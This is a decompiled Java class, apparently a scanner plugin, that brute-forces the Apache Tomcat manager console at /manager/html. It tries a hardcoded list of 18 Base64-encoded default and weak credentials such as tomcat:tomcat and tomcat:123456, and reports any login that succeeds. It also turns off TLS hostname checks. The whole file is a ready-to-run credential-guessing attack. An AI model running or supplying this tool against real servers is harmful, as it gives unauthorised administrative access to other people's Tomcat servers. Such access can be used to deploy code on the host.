/*
 * Decompiled with CFR 0.152.
 */
import java.io.IOException;
import java.util.concurrent.TimeUnit;
import javax.net.ssl.HostnameVerifier;
import javax.net.ssl.SSLSession;
import okhttp3.MediaType;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.Response;

public class ADMIN_PAGE {
    private String name = "Tomcat \u540e\u53f0\u6cc4\u6f0f";
    private String descript = "Tomcat \u540e\u53f0\u754c\u9762/manager/html\uff0c\u8be5POC\u4f1a\u5c1d\u8bd5\u4e00\u4e9b\u5e38\u89c1\u5f31\u53e3\u4ee4\u3002";
    private String code = "Tomcat \u540e\u53f0\u6cc4\u6f0f";
    HostnameVerifier hostnameVerifier = new HostnameVerifier(){

        @Override
        public boolean verify(String hostname, SSLSession session) {
            return true;
        }
    };
    private final OkHttpClient okHttpClient = new OkHttpClient.Builder().connectTimeout(200L, TimeUnit.SECONDS).readTimeout(200L, TimeUnit.SECONDS).writeTimeout(200L, TimeUnit.SECONDS).hostnameVerifier(this.hostnameVerifier).build();

    public String Check(String target) throws IOException {
        String payloadList = "Basic dG9tY2F0OnRvbWNhdA==|Basic dG9tY2F0OmFkbWlu|Basic dG9tY2F0OnJvb3Q=|Basic dG9tY2F0OnRlc3Q=|Basic dG9tY2F0OmFkbWluODg4|Basic dG9tY2F0OnRvbWNhdDg4OA==|Basic dG9tY2F0OjEyMzQ1Ng==|Basic dG9tY2F0OjEyMw==|Basic dG9tY2F0OjExMTExMQ==|Basic dG9tY2F0OjEyMzQ1Njc4|Basic dG9tY2F0OjAwMDAwMA==|Basic dG9tY2F0OjEyMzQ1Njc4OTA=|Basic dG9tY2F0OjEyMzQ1Njc4OQ==|Basic dG9tY2F0OnJvb3RAMTIz|Basic dG9tY2F0OnJvb3Q4ODg=|Basic dG9tY2F0OnRvbWNhdDEyMzQ1Ng==|Basic dG9tY2F0OmFkbWluMTIzNDU2|Basic dG9tY2F0OmFkbWluMTIz";
        String payloadUrl = target + "manager/html";
        try {
            Request.Builder builder = new Request.Builder();
            MediaType JSON = MediaType.parse((String)"text/xml' charset=utf-8");
            Request request = builder.get().url(payloadUrl).build();
            Response response = this.okHttpClient.newCall(request).execute();
            String checkRes = "";
            if (response.code() == 404) {
                return "\u672a\u53d1\u73b0\u6f0f\u6d1e" + this.name;
            }
            checkRes = checkRes + "\u5b58\u5728\u540e\u53f0\u8def\u5f84\u6cc4\u6f0f/manager/html";
            Response responseUser = null;
            for (String payload : payloadList.split("\\|")) {
                Request.Builder builderUser = new Request.Builder();
                builderUser.addHeader("Authorization", payload);
                System.out.println(payload);
                Request requestUser = builderUser.get().url(payloadUrl).build();
                responseUser = this.okHttpClient.newCall(requestUser).execute();
                if (responseUser.code() != 200) continue;
                checkRes = checkRes + "(" + this.name + "|" + payload + ")";
                return checkRes;
            }
            return checkRes;
        }
        catch (IOException e) {
            System.out.println(e.toString());
            return "Url \u8bf7\u6c42\u5931\u8d25\uff0c\u672a\u53d1\u73b0 " + this.name;
        }
    }

    public String Verify(String target, String callbackDomain) throws IOException {
        String payloadUrl = target + "manager/html";
        String payloadList = "Basic dG9tY2F0OnRvbWNhdA==|Basic dG9tY2F0OmFkbWlu|Basic dG9tY2F0OnJvb3Q=|Basic dG9tY2F0OnRlc3Q=|Basic dG9tY2F0OmFkbWluODg4|Basic dG9tY2F0OnRvbWNhdDg4OA==|Basic dG9tY2F0OjEyMzQ1Ng==|Basic dG9tY2F0OjEyMw==|Basic dG9tY2F0OjExMTExMQ==|Basic dG9tY2F0OjEyMzQ1Njc4|Basic dG9tY2F0OjAwMDAwMA==|Basic dG9tY2F0OjEyMzQ1Njc4OTA=|Basic dG9tY2F0OjEyMzQ1Njc4OQ==|Basic dG9tY2F0OnJvb3RAMTIz|Basic dG9tY2F0OnJvb3Q4ODg=|Basic dG9tY2F0OnRvbWNhdDEyMzQ1Ng==|Basic dG9tY2F0OmFkbWluMTIzNDU2|Basic dG9tY2F0OmFkbWluMTIz";
        try {
            Response response = this.okHttpClient.newCall(new Request.Builder().get().url(payloadUrl).build()).execute();
            if (response.code() == 404) {
                return "未确认：/manager/html 不存在";
            }
            for (String payload : payloadList.split("\\|")) {
                Response responseUser = this.okHttpClient.newCall(new Request.Builder().addHeader("Authorization", payload).get().url(payloadUrl).build()).execute();
                if (responseUser.code() != 200) continue;
                String cred = new String(java.util.Base64.getDecoder().decode(payload.substring(6)), "UTF-8");
                return "已验证：Tomcat 后台弱口令可用（" + cred + "），可登录 /manager/html";
            }
            return "疑似：/manager/html 存在（HTTP " + response.code() + "），弱口令未命中";
        } catch (IOException e) {
            System.out.println(e.toString());
            return "Url 请求失败，未确认 " + this.name;
        }
    }

    public static void main(String[] args) throws IOException {
        ADMIN_PAGE c = new ADMIN_PAGE();
        System.out.println(c.Check("http://127.0.0.1:8081/"));
    }
}

